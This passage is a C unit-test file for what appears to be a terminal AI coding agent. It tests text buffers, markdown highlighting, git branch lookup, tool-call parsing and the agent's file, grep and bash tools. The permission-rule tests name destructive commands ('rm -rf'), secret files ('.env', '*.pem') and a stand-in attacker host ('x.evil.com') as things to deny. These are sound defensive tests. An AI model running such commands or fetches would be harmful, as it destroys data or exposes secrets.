/* Unit tests for corbienest internals. Build & run with `make test`. */
#define _GNU_SOURCE
#include <math.h>
#include "../src/common.h"
#include "../lib/codeindex/codeindex.h"
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <netinet/in.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>

static int g_fail = 0, g_pass = 0;
#define CHECK(cond) do { if (cond) g_pass++; else { g_fail++; fprintf(stderr, "  FAIL %s:%d: %s\n", __FILE__, __LINE__, #cond); } } while (0)
#define CHECK_STR(a, b) do { const char *_a = (a), *_b = (b); if (_a && _b && !strcmp(_a, _b)) g_pass++; else { g_fail++; fprintf(stderr, "  FAIL %s:%d: \"%s\" != \"%s\"\n", __FILE__, __LINE__, _a ? _a : "(null)", _b ? _b : "(null)"); } } while (0)

/* capture stdout into a buffer while fn runs */
static char *capture(void (*fn)(void *), void *ud) {
    fflush(stdout);
    char path[] = "/tmp/crowtest_XXXXXX";
    int fd = mkstemp(path);
    int saved = dup(STDOUT_FILENO);
    dup2(fd, STDOUT_FILENO);
    fn(ud);
    fflush(stdout);
    dup2(saved, STDOUT_FILENO); close(saved);
    close(fd);
    size_t n; char *d = read_whole_file(path, &n, 0);
    unlink(path);
    return d;
}

/* ---------- sbuf ---------- */
static void test_sbuf(void) {
    sbuf b; sb_init(&b);
    sb_puts(&b, "hello"); sb_putc(&b, ' '); sb_printf(&b, "%d-%s", 42, "x");
    CHECK_STR(b.data, "hello 42-x");
    CHECK(b.len == 10);
    for (int i = 0; i < 1000; i++) sb_puts(&b, "0123456789");
    CHECK(b.len == 10010);
    char *d = sb_detach(&b);
    CHECK(strlen(d) == 10010); CHECK(b.len == 0 && b.data == NULL);
    free(d);
    sb_free(&b);
}

/* ---------- markdown printer ---------- */
static void md_run(void *ud) {
    md_state m; md_init(&m); const char *s = ud;
    for (size_t i = 0; s[i]; i++) md_feed(&m, s + i, 1);   /* tiny chunks exercise pending state */
    md_finish(&m);
}
static void test_md(void) {
    {   /* where the conversation is kept and mapped, code carries the theme's role; elsewhere (a pipe) the terminal's cyan */
        term_sb_test(true);
        char *r = capture(md_run, "a `d` e\n```c\nint x;\n```\n");
        CHECK(strstr(r, "\x1b[1005m`d`") != NULL && strstr(r, "\x1b[36m") == NULL && strstr(r, "int") != NULL);
        free(r);
        term_sb_test(false);
    }
    char *o = capture(md_run, "a **b** c `d` e\n```\nx*y*\n```\n");
    CHECK(strstr(o, "a " C_BOLD "b" C_RESET " c " C_CYAN "`d`" C_RESET " e") != NULL);   /* bold + inline code */
    CHECK(strstr(o, "x*y*") != NULL);                                                     /* no bold inside fence */
    free(o);
    o = capture(md_run, "2 * 3 * 4");   /* lone stars survive */
    CHECK(strstr(o, "2 * 3 * 4") != NULL);
    free(o);
}

/* the text with its ANSI escapes taken out: what the reader sees, column for column */
static char *plain_of(const char *s) {
    sbuf b; sb_init(&b);
    for (const char *p = s; *p; p++) {
        if (*p == '\x1b' && p[1] == '[') { p += 2; while (*p && !((*p >= '@' && *p <= '~'))) p++; continue; }
        sb_putc(&b, *p);
    }
    return sb_detach(&b);
}
static void test_highlight(void) {
    /* the printer: a fence's language colours its keywords, strings, comments and numbers */
    char *o = capture(md_run, "```python\ndef f(x):  # note\n    return 'a' + 10\n```\n");
    CHECK(strstr(o, C_MAGENTA "def" C_RESET) != NULL && strstr(o, C_MAGENTA "return" C_RESET) != NULL);
    CHECK(strstr(o, C_GRAY "# note" C_RESET) != NULL && strstr(o, C_GREEN "'a'" C_RESET) != NULL && strstr(o, C_YELLOW "10" C_RESET) != NULL);
    char *pl = plain_of(o);
    CHECK(strstr(pl, "def f(x):  # note") != NULL && strstr(pl, "    return 'a' + 10") != NULL);   /* the text is what it was */
    free(pl); free(o);
    o = capture(md_run, "```c\nint x");   /* a last line that never ends is still printed, highlighted */
    CHECK(strstr(o, C_MAGENTA "int" C_RESET) != NULL && strstr(o, "x") != NULL);
    free(o);
    o = capture(md_run, "```\nx = 1  # plain\n```\n");   /* no language: no colour inside */
    CHECK(strstr(o, C_MAGENTA) == NULL && strstr(o, C_GRAY "# plain") == NULL && strstr(o, "x = 1  # plain") != NULL);
    free(o);
    /* the function itself: each language's comments and strings, a string's escaped quote, an identifier in a word */
    const char *cases[][3] = {
        { "c", "int x = 10; // hi \"q\"", "int" },
        { "js", "const s = \"a\\\"b\"; /* c */ let y = 2", "const" },
        { "sh", "if [ -f x ]; then echo '#not' # yes", "if" },
        { "json", "{\"k\": true, \"n\": null}", "true" },
    };
    for (unsigned i = 0; i < sizeof cases / sizeof *cases; i++) {
        sbuf h; sb_init(&h);
        highlight_line(cases[i][0], cases[i][1], &h, C_CYAN);
        CHECK(strstr(h.data, C_CYAN) != NULL && strstr(h.data, cases[i][2]) != NULL);
        char *pl2 = plain_of(h.data);
        CHECK(strcmp(pl2, cases[i][1]) == 0);
        free(pl2); sb_free(&h);
    }
    sbuf h; sb_init(&h);
    highlight_line("python", "value = 'it''s'  # end", &h, C_CYAN);
    CHECK(strstr(h.data, C_GRAY "# end" C_RESET) != NULL && strstr(h.data, "'it'") != NULL);
    sb_free(&h);
    sbuf k; sb_init(&k);
    highlight_line("c", "int classy = 2; defer_x = iffy", &k, C_CYAN);   /* keywords are whole words only */
    CHECK(strstr(k.data, C_MAGENTA "int" C_RESET) != NULL && strstr(k.data, C_MAGENTA "classy") == NULL && strstr(k.data, C_MAGENTA "iffy") == NULL);
    sb_free(&k);
}

/* ---------- the git branch of a directory (the status bar's location line) ---------- */
static void write_text(const char *path, const char *text) {
    FILE *f = fopen(path, "w"); if (f) { fputs(text, f); fclose(f); }
}
static void test_gitbranch(void) {
    char root[] = "/tmp/crowtest_git_XXXXXX";
    CHECK(mkdtemp(root) != NULL);
    char p[600], b[256];
    /* a repository on a branch with a slash in its name, and a directory below it */
    snprintf(p, sizeof p, "%s/repo", root); mkdir(p, 0700);
    snprintf(p, sizeof p, "%s/repo/.git", root); mkdir(p, 0700);
    snprintf(p, sizeof p, "%s/repo/.git/HEAD", root); write_text(p, "ref: refs/heads/feature/status\n");
    snprintf(p, sizeof p, "%s/repo/src", root); mkdir(p, 0700);
    snprintf(p, sizeof p, "%s/repo/src/deep", root); mkdir(p, 0700);
    b[0] = 0;
    CHECK(git_branch(p, b, sizeof b) == 1 && !strcmp(b, "feature/status"));   /* found above the directory itself */
    snprintf(p, sizeof p, "%s/repo", root);
    CHECK(git_branch(p, b, sizeof b) == 1 && !strcmp(b, "feature/status"));
    /* a detached HEAD: the commit, seven digits */
    snprintf(p, sizeof p, "%s/repo/.git/HEAD", root); write_text(p, "0123456789abcdef0123456789abcdef01234567\n");
    snprintf(p, sizeof p, "%s/repo", root);
    CHECK(git_branch(p, b, sizeof b) == 1 && !strcmp(b, "0123456"));
    /* a linked worktree: .git is a file that names the git directory */
    snprintf(p, sizeof p, "%s/wt", root); mkdir(p, 0700);
    snprintf(p, sizeof p, "%s/wt/.git", root); write_text(p, "gitdir: /tmp/nonexistent-but-named\n");
    CHECK(git_branch(p, b, sizeof b) == 0);   /* the directory named is not there: no branch, not a crash */
    /* a directory outside any repository */
    snprintf(p, sizeof p, "%s", root);
    CHECK(git_branch(p, b, sizeof b) == 0);
    CHECK(git_branch(NULL, b, sizeof b) == 0);
    CHECK(git_branch("?", b, sizeof b) == 0);   /* what the status bar passes when getcwd failed: no '/' to walk up by */
}

/* ---------- text tool call recovery ---------- */
static void test_text_tool_calls(void) {
    cJSON *a = parse_text_tool_calls("blah\n<tool_call>\n<function=grep>\n<parameter=pattern>\nrange\n</parameter>\n<parameter=path>\n.\n</parameter>\n</function>\n</tool_call>");
    CHECK(a && cJSON_GetArraySize(a) == 1);
    if (a) {
        cJSON *fn = cJSON_GetObjectItem(cJSON_GetArrayItem(a, 0), "function");
        CHECK_STR(cJSON_GetObjectItem(fn, "name")->valuestring, "grep");
        cJSON *args = cJSON_GetObjectItem(fn, "arguments");
        CHECK_STR(cJSON_GetObjectItem(args, "pattern")->valuestring, "range");
        CHECK_STR(cJSON_GetObjectItem(args, "path")->valuestring, ".");
        cJSON_Delete(a);
    }
    a = parse_text_tool_calls("<tool_call>{\"name\":\"bash\",\"arguments\":{\"command\":\"ls\"}}</tool_call>");
    CHECK(a && cJSON_GetArraySize(a) == 1);
    if (a) { CHECK_STR(cJSON_GetObjectItem(cJSON_GetObjectItem(cJSON_GetObjectItem(cJSON_GetArrayItem(a,0),"function"),"arguments"),"command")->valuestring, "ls"); cJSON_Delete(a); }
    /* multi-line parameter value keeps inner newlines */
    a = parse_text_tool_calls("<function=write_file><parameter=path>x.txt</parameter><parameter=content>\nline1\nline2\n</parameter></function>");
    CHECK(a != NULL);
    if (a) { CHECK_STR(cJSON_GetObjectItem(cJSON_GetObjectItem(cJSON_GetObjectItem(cJSON_GetArrayItem(a,0),"function"),"arguments"),"content")->valuestring, "line1\nline2"); cJSON_Delete(a); }
    CHECK(parse_text_tool_calls("plain text with <b>html</b>") == NULL);
    CHECK(parse_text_tool_calls("") == NULL);
}

/* ---------- tools ---------- */
static void test_tools_body(void *ud);
static void test_tools(void) { char *o = capture(test_tools_body, NULL); CHECK(strstr(o, "Run this command?") != NULL); free(o); }

/* write_file's preview: a write that runs unasked is folded (its head says how many lines, the body is a fold),
 * and a write the user is asked about shows its first lines as before, unfolded */
static void write_preview_body(void *ud) {
    const char *which = ud;
    char dir[] = "/tmp/crowtest_wp_XXXXXX";
    CHECK(mkdtemp(dir) != NULL);
    char old[4096]; CHECK(getcwd(old, sizeof old) != NULL);
    CHECK(chdir(dir) == 0);
    sbuf body; sb_init(&body);
    for (int i = 0; i < 30; i++) sb_printf(&body, "line %d of the file\n", i);
    cJSON *a = cJSON_CreateObject();
    cJSON_AddStringToObject(a, "path", "long.txt");
    cJSON_AddStringToObject(a, "content", body.data);
    sbuf out; sb_init(&out);
    g_cfg.show_write = !strcmp(which, "hidden") ? false : true;
    if (!strcmp(which, "unasked") || !strcmp(which, "hidden")) { g_cfg.mode = MODE_AUTO; g_cfg.interactive = false; }
    else { g_cfg.mode = MODE_MANUAL; g_cfg.interactive = true; }
    /* the asked write really asks: its answer is read from stdin, which make's own may never give (a terminal waits
     * for a key, an open pipe or socket for ever), so the question reads /dev/null: end of input, which is a no */
    int saved_in = dup(STDIN_FILENO), devnull = open("/dev/null", O_RDONLY);
    if (devnull >= 0) { dup2(devnull, STDIN_FILENO); close(devnull); }
    tools_execute("write_file", a, &out);
    if (saved_in >= 0) { dup2(saved_in, STDIN_FILENO); close(saved_in); }
    cJSON_Delete(a); sb_free(&out); sb_free(&body);
    CHECK(chdir(old) == 0);
    g_cfg.mode = MODE_AUTO; g_cfg.interactive = false;
}
static void test_write_preview(void) {
    /* no full screen here (the unit build has none), so term_fold_begin is false and the preview keeps its lines: a
     * fold is a screen feature and is checked in the pty. What the unit build can prove is the decision: an asked
     * write never folds, and an unasked one shows the same first line either way. */
    char *o = capture(write_preview_body, (void *)"unasked");
    CHECK(strstr(o, "line 0 of the file") != NULL);
    CHECK(strstr(o, TERM_FOLD_CLOSED) == NULL);                 /* no screen: no fold, as term_fold_begin says */
    free(o);
    char *q = capture(write_preview_body, (void *)"asked");
    CHECK(strstr(q, TERM_FOLD_CLOSED) == NULL);                 /* asked: never folded */
    CHECK(strstr(q, "line 0 of the file") != NULL);
    free(q);
    char *h = capture(write_preview_body, (void *)"hidden");   /* /config write hide: an unasked write prints no header and no preview */
    CHECK(strstr(h, "line 0 of the file") == NULL && strstr(h, "create ") == NULL);
    free(h);
    g_cfg.show_write = true;
}
static void test_sb_spill(void) {
    sb_spill sp; memset(&sp, 0, sizeof sp);
    char line[64];
    bool all = true;
    for (int i = 0; i < 20000; i++) {   /* lines of different lengths, the empty one too, each with its fold state */
        int n = i % 7 == 0 ? 0 : snprintf(line, sizeof line, "\x1b[2mline %d\x1b[0m", i);
        all = sb_spill_append(&sp, line, (size_t)n, (sb_meta){ i, (unsigned char)(i % 3), i % 2 == 1 }) && all;
    }
    CHECK(all && sp.n == 20000 && sp.fd > 0);
    CHECK((fcntl(sp.fd, F_GETFD) & FD_CLOEXEC) != 0);   /* not handed to the commands the tools run */
    sb_meta m = { 0, 0, false };   /* (set only by a read that succeeds: GCC -O2 would call it maybe-uninitialized) */
    char *t = sb_spill_read(&sp, 12345, &m);
    CHECK(t && !strcmp(t, "\x1b[2mline 12345\x1b[0m") && m.fold == 12345 && m.kind == (unsigned char)(12345 % 3) && m.hidden);
    free(t);
    t = sb_spill_read(&sp, 14, &m);    /* (14 % 7 == 0: the empty line) */
    CHECK(t && !*t && m.fold == 14 && !m.hidden);
    free(t);
    CHECK(sb_spill_read(&sp, 20000, &m) == NULL && sb_spill_read(&sp, -1, &m) == NULL);
    /* a stack: the newest lines leave, and what is appended next takes their place */
    sb_spill_pop(&sp, 5000);
    CHECK(sp.n == 15000);
    CHECK(sb_spill_append(&sp, "after the pop", 13, (sb_meta){ 7, 1, false }));
    t = sb_spill_read(&sp, 15000, &m);
    CHECK(t && !strcmp(t, "after the pop") && m.fold == 7);
    free(t);
    t = sb_spill_read(&sp, 14999, &m);
    CHECK(t && !strcmp(t, "\x1b[2mline 14999\x1b[0m"));   /* the line under it is as it was */
    free(t);
    sb_spill_reset(&sp);
    CHECK(sp.n == 0 && sb_spill_read(&sp, 0, &m) == NULL);
    CHECK(sb_spill_append(&sp, "fresh", 5, (sb_meta){ 0, 0, false }));
    t = sb_spill_read(&sp, 0, NULL);
    CHECK(t && !strcmp(t, "fresh"));
    free(t);
    sb_spill_close(&sp);
    CHECK(sp.fd == 0 && sp.n == 0 && sp.off == NULL);

    /* the model: past SB_MAX_LINES the oldest lines go to the file, and all of them come back, in order */
    term_sb_test(true);
    char buf[64];
    for (int i = 0; i < 25000; i++) { snprintf(buf, sizeof buf, "row %d\n", i); term_sb_test_feed(buf); }
    int first = term_sb_first(), n = term_sb_nlines();
    CHECK(first > 0 && n <= 8001);                        /* memory stays bounded */
    CHECK(first + n == 25001);                            /* nothing lost: the file and memory join up (the last line is the empty one output goes on) */
    snprintf(buf, sizeof buf, "row %d", first);
    CHECK(!strcmp(term_sb_line(0), buf));                 /* memory starts where the file ends */
    int epoch = term_sb_epoch();
    CHECK(term_sb_load_older(SB_LOAD_LINES) == SB_LOAD_LINES && term_sb_first() == first - SB_LOAD_LINES && term_sb_epoch() != epoch);
    snprintf(buf, sizeof buf, "row %d", first - SB_LOAD_LINES);
    CHECK(!strcmp(term_sb_line(0), buf));                 /* the lines just before, in front */
    while (term_sb_load_older(SB_LOAD_LINES) > 0) {}
    CHECK(term_sb_first() == 0 && term_sb_nlines() == 25001);
    CHECK(!strcmp(term_sb_line(0), "row 0") && !strcmp(term_sb_line(24999), "row 24999"));
    bool order = true;
    for (int i = 0; i < 25000 && order; i++) { snprintf(buf, sizeof buf, "row %d", i); order = !strcmp(term_sb_line(i), buf); }
    CHECK(order);
    term_sb_test_feed("one more\n");                     /* output again, nobody scrolled back: memory is cut down again */
    CHECK(term_sb_nlines() <= 8001 && term_sb_first() + term_sb_nlines() == 25002);
    term_sb_test_feed("\x1b[2J");                        /* a clear empties the file too */
    CHECK(term_sb_first() == 0);
    term_sb_test(false);

    /* Ctrl+O reaches folds in the file: a fold at the start, then enough lines to spill it */
    const char *body = "b1\nb2\nb3\nb4\nb5\nb6\n";
    term_sb_test(true);
    term_sb_test_fold("  " TERM_FOLD_CLOSED " first fold", body);
    for (int i = 0; i < 20000; i++) { snprintf(buf, sizeof buf, "row %d\n", i); term_sb_test_feed(buf); }
    CHECK(term_sb_first() > 8);                           /* the head and its body are in the file */
    CHECK(term_fold_all() == 1);                          /* opened there */
    while (term_sb_load_older(SB_LOAD_LINES) > 0) {}
    CHECK(strstr(term_sb_line(0), TERM_FOLD_OPEN " first fold") && strstr(term_sb_line(0), TERM_FOLD_HINT_COLLAPSE));   /* its mark turned on the way back */
    CHECK(!term_sb_hidden(1) && !term_sb_hidden(6) && !strcmp(term_sb_line(6), "b6"));
    CHECK(term_fold_all() == 1);                          /* in memory now: closed again */
    CHECK(strstr(term_sb_line(0), TERM_FOLD_CLOSED " first fold") && strstr(term_sb_line(0), TERM_FOLD_HINT_EXPAND) && term_sb_hidden(1));
    term_sb_test(false);

    /* the file's last line is a head, its body in memory: the first spill cuts 8001 lines down to 6000, so lines
     * 0-2000 go and line 2000 is the head */
    term_sb_test(true);
    for (int i = 0; i < 2000; i++) { snprintf(buf, sizeof buf, "pre %d\n", i); term_sb_test_feed(buf); }
    term_sb_test_fold("  " TERM_FOLD_CLOSED " split fold", body);
    for (int i = 0; i < 7000; i++) { snprintf(buf, sizeof buf, "row %d\n", i); term_sb_test_feed(buf); }
    CHECK(term_sb_first() == 2001 && !strcmp(term_sb_line(0), "b1") && term_sb_hidden(0));   /* the head in the file, the body here */
    CHECK(term_fold_all() == 1 && !term_sb_hidden(0) && !term_sb_hidden(5));                  /* the body opens */
    CHECK(term_sb_load_older(1) == 1);
    CHECK(strstr(term_sb_line(0), TERM_FOLD_OPEN " split fold") && strstr(term_sb_line(0), TERM_FOLD_HINT_COLLAPSE));   /* and its head comes back open */
    CHECK(term_fold_all() == 1 && strstr(term_sb_line(0), TERM_FOLD_CLOSED) && term_sb_hidden(1));
    term_sb_test(false);
}
static void test_fold_head(void) {
    /* the head as written: "(ctrl+o to expand)" after it, dim, two spaces before it */
    sbuf h; sb_init(&h); sb_puts(&h, "  " TERM_FOLD_CLOSED " $ ls  (+40 lines)"); fold_hint_put(&h, false);
    CHECK(!strcmp(h.data, "  " TERM_FOLD_CLOSED " $ ls  (+40 lines)  " C_DIM TERM_FOLD_HINT_EXPAND C_RESET));
    /* opened: the mark and the hint turn together, the rest as it was */
    char *o = fold_head_turn(h.data, true);
    CHECK(!strcmp(o, "  " TERM_FOLD_OPEN " $ ls  (+40 lines)  " C_DIM TERM_FOLD_HINT_COLLAPSE C_RESET));
    char *c = fold_head_turn(o, false);   /* and back: the text it started as */
    CHECK(!strcmp(c, h.data));
    free(o); free(c);
    /* turning a head to the state it is in changes nothing */
    char *same = fold_head_turn(h.data, false);
    CHECK(!strcmp(same, h.data));
    free(same);
    /* a head without the hint (written before it existed, or a sub-agent log's): only the mark */
    char *m = fold_head_turn(TERM_FOLD_CLOSED " 12 lines", true);
    CHECK(!strcmp(m, TERM_FOLD_OPEN " 12 lines"));
    free(m);
    /* only the first mark turns: a ▸ in the command's own text stays */
    char *f = fold_head_turn(TERM_FOLD_CLOSED " $ echo " TERM_FOLD_CLOSED, true);
    CHECK(!strcmp(f, TERM_FOLD_OPEN " $ echo " TERM_FOLD_CLOSED));
    free(f);
    char *e = fold_head_turn(NULL, true);
    CHECK(e && !*e);
    free(e);
    sb_free(&h);
}
static void test_tools_body(void *ud) {
    (void)ud;
    char dir[] = "/tmp/crowtest_dir_XXXXXX";
    CHECK(mkdtemp(dir) != NULL);
    char old[4096]; CHECK(getcwd(old, sizeof old) != NULL);
    CHECK(chdir(dir) == 0);
    g_cfg.mode = MODE_AUTO;   /* no confirmations */
    sbuf out; sb_init(&out);
    cJSON *a;

    /* write_file creates parent dirs */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddStringToObject(a, "content", "one\ntwo\nthree\n");
    CHECK(tools_execute("write_file", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(is_file("sub/dir/f.txt"));
    sb_clear(&out);

    /* read_file with numbers, offset/limit */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt");
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "     1| one\n     2| two\n     3| three\n") != NULL);
    sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddNumberToObject(a, "offset", 2); cJSON_AddNumberToObject(a, "limit", 1);
    CHECK(tools_execute("read_file", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK_STR(out.data, "     2| two\n");
    sb_clear(&out);

    /* edit_file: unique replace, not-found, ambiguous, replace_all */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddStringToObject(a, "old_string", "two"); cJSON_AddStringToObject(a, "new_string", "2");
    CHECK(tools_execute("edit_file", a, &out) == TOOL_OK); cJSON_Delete(a); sb_clear(&out);
    size_t n; char *d = read_whole_file("sub/dir/f.txt", &n, 0); CHECK_STR(d, "one\n2\nthree\n"); free(d);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddStringToObject(a, "old_string", "nope"); cJSON_AddStringToObject(a, "new_string", "x");
    CHECK(tools_execute("edit_file", a, &out) == TOOL_ERROR); cJSON_Delete(a); CHECK(strstr(out.data, "not found") != NULL); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddStringToObject(a, "old_string", "e"); cJSON_AddStringToObject(a, "new_string", "E");
    CHECK(tools_execute("edit_file", a, &out) == TOOL_ERROR); cJSON_Delete(a); CHECK(strstr(out.data, "occurs") != NULL); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub/dir/f.txt"); cJSON_AddStringToObject(a, "old_string", "e"); cJSON_AddStringToObject(a, "new_string", "E"); cJSON_AddBoolToObject(a, "replace_all", true);
    CHECK(tools_execute("edit_file", a, &out) == TOOL_OK); cJSON_Delete(a); sb_clear(&out);
    d = read_whole_file("sub/dir/f.txt", &n, 0); CHECK_STR(d, "onE\n2\nthrEE\n"); free(d);

    /* list_dir */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "sub");
    CHECK(tools_execute("list_dir", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "dir/") != NULL); sb_clear(&out);

    /* grep */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "pattern", "thr.E"); cJSON_AddStringToObject(a, "path", ".");
    CHECK(tools_execute("grep", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "f.txt:3:thrEE") != NULL); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "pattern", "zzz");
    CHECK(tools_execute("grep", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "No matches") != NULL); sb_clear(&out);

    /* exit: the program is ended after the turn, and only the main agent may ask */
    tools_exit_clear();
    CHECK(tools_execute("exit", NULL, &out) == TOOL_OK && tools_exit_asked()); sb_clear(&out);
    tools_exit_clear();
    CHECK(!tools_exit_asked());
    {
        cJSON *defs = tools_definitions(); bool found = false; cJSON *t;
        cJSON_ArrayForEach(t, defs) {
            cJSON *fn = cJSON_GetObjectItemCaseSensitive(t, "function");
            cJSON *nm = fn ? cJSON_GetObjectItemCaseSensitive(fn, "name") : NULL;
            if (cJSON_IsString(nm) && !strcmp(nm->valuestring, "exit")) found = true;
        }
        CHECK(found); cJSON_Delete(defs);
    }

    /* bash: output + exit code, stderr merged, timeout */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "command", "echo out; echo err 1>&2; exit 3");
    CHECK(tools_execute("bash", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "out\n") && strstr(out.data, "err\n") && strstr(out.data, "exit code: 3")); sb_clear(&out);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "command", "sleep 5; echo late"); cJSON_AddNumberToObject(a, "timeout", 1);
    CHECK(tools_execute("bash", a, &out) == TOOL_OK); cJSON_Delete(a);
    CHECK(strstr(out.data, "timed out") && strstr(out.data, "exit code: 124") && !strstr(out.data, "late")); sb_clear(&out);
    /* shell quoting in grep pattern with quotes */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "pattern", "it's"); cJSON_AddStringToObject(a, "path", ".");
    CHECK(tools_execute("grep", a, &out) == TOOL_OK); cJSON_Delete(a); sb_clear(&out);

    /* non-interactive denial when not yolo */
    g_cfg.mode = MODE_MANUAL; g_cfg.interactive = false;
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "command", "echo hi");
    CHECK(tools_execute("bash", a, &out) == TOOL_DENIED); cJSON_Delete(a);
    CHECK(strstr(out.data, "denied") != NULL); sb_clear(&out);
    g_cfg.mode = MODE_AUTO;

    /* unknown tool */
    a = cJSON_CreateObject();
    CHECK(tools_execute("nope", a, &out) == TOOL_ERROR); cJSON_Delete(a); sb_clear(&out);

    /* read binary / missing */
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "missing.txt");
    CHECK(tools_execute("read_file", a, &out) == TOOL_ERROR); cJSON_Delete(a); sb_clear(&out);
    write_whole_file("bin.dat", "ab\0cd", 5);
    a = cJSON_CreateObject(); cJSON_AddStringToObject(a, "path", "bin.dat");
    CHECK(tools_execute("read_file", a, &out) == TOOL_ERROR); cJSON_Delete(a); CHECK(strstr(out.data, "binary") != NULL); sb_clear(&out);

    /* todo_write: the list is checked, then kept (and an empty one clears it) */
    cJSON *tl = cJSON_Parse("{\"todos\":[{\"content\":\"read\",\"status\":\"completed\"},{\"content\":\"edit\",\"status\":\"in_progress\"},{\"content\":\"test\",\"status\":\"pending\"}]}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_OK && tools_todos_get() && cJSON_GetArraySize(tools_todos_get()) == 3);
    CHECK(strstr(out.data, "Tasks (1 of 3 done)") && strstr(out.data, "◐ edit")); sb_clear(&out); cJSON_Delete(tl);
    tl = cJSON_Parse("{\"todos\":[{\"content\":\"a\",\"status\":\"in_progress\"},{\"content\":\"b\",\"status\":\"in_progress\"}]}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_ERROR && strstr(out.data, "only one task")); sb_clear(&out); cJSON_Delete(tl);
    tl = cJSON_Parse("{\"todos\":[{\"content\":\"a\",\"status\":\"doing\"}]}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_ERROR && strstr(out.data, "status must be")); sb_clear(&out); cJSON_Delete(tl);
    tl = cJSON_Parse("{\"todos\":\"x\"}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_ERROR && strstr(out.data, "must be an array")); sb_clear(&out); cJSON_Delete(tl);
    tl = cJSON_Parse("{\"todos\":[{\"status\":\"pending\"}]}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_ERROR && strstr(out.data, "no content")); sb_clear(&out); cJSON_Delete(tl);
    tl = cJSON_Parse("{\"todos\":[]}");
    CHECK(tools_execute("todo_write", tl, &out) == TOOL_OK && strstr(out.data, "cleared") && tools_todos_get() && !cJSON_GetArraySize(tools_todos_get())); sb_clear(&out); cJSON_Delete(tl);
    tools_todos_set(NULL);

    /* permission rules: glob patterns, and deny beats ask beats allow (pure: nothing is written to the config) */
    CHECK(glob_match("rm *", "rm -rf b") && !glob_match("rm *", "arm x") && glob_match("a?c", "abc") && !glob_match("a?c", "ac"));
    CHECK(glob_match("*.env", "x/y/.env") && glob_match("*", "") && glob_match("", "") && !glob_match("", "a") && glob_match("a**b", "a/x/b"));
    CHECK(!glob_match("*x*y", "axbyz") && glob_match("*x*y", "axxy") && !glob_match("rm *", "rmdir x"));
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "rm -rf b") == VERDICT_DENY);
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "cd a && rm -rf b") == VERDICT_DENY);   /* a part of a chain */
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "X=1 rm f") == VERDICT_DENY);           /* a leading assignment */
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "/bin/rm f") == VERDICT_DENY);          /* a path in front of the program */
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "ls $(rm x)") == VERDICT_ASK);          /* a subshell the rule cannot see into */
    CHECK(perm_rule_verdict("deny bash rm *", "bash", "ls -la") == VERDICT_NONE);
    CHECK(perm_rule_verdict("ask bash git push*", "bash", "git push origin") == VERDICT_ASK);
    CHECK(perm_rule_verdict("bash git status", "bash", "git status -s") == VERDICT_ALLOW);   /* the old allow rules are as they were */
    CHECK(perm_rule_verdict("bash git status", "bash", "git status; rm x") == VERDICT_NONE);
    CHECK(perm_rule_verdict("deny bash rm", "edit", "x") == VERDICT_NONE);                    /* a rule is for its own tool */
    CHECK(perm_rule_verdict("deny edit .env", "edit", ".env") == VERDICT_DENY);
    CHECK(perm_rule_verdict("deny edit *.pem", "edit", "keys/a.pem") == VERDICT_DENY);
    CHECK(perm_rule_verdict("deny edit .env", "edit", "a.env") == VERDICT_NONE);
    CHECK(perm_rule_verdict("edit", "edit", "a.c") == VERDICT_ALLOW);
    CHECK(perm_rule_verdict("deny fetch *.evil.com", "fetch", "https://x.evil.com/p") == VERDICT_DENY);   /* a host pattern */
    CHECK(perm_rule_verdict("ask fetch https://docs.x.org/*", "fetch", "https://docs.x.org/a") == VERDICT_ASK);   /* a URL pattern */
    CHECK(perm_rule_verdict("fetch docs.x.org", "fetch", "https://docs.x.org/a") == VERDICT_ALLOW);
    CHECK(perm_rule_verdict(NULL, "bash", "ls") == VERDICT_NONE && perm_rule_verdict("deny bash", "bash", "ls") == VERDICT_NONE);

    /* hooks: which line is an event's hook, for which tool, and its command */
    const char *hc = NULL;
    CHECK(hook_match("pre bash echo hi", "pre", "bash", &hc) && !strcmp(hc, "echo hi"));
    CHECK(hook_match("pre bash* make", "pre", "bashful", NULL) && hook_match("pre * exit 2", "pre", "fetch", NULL));
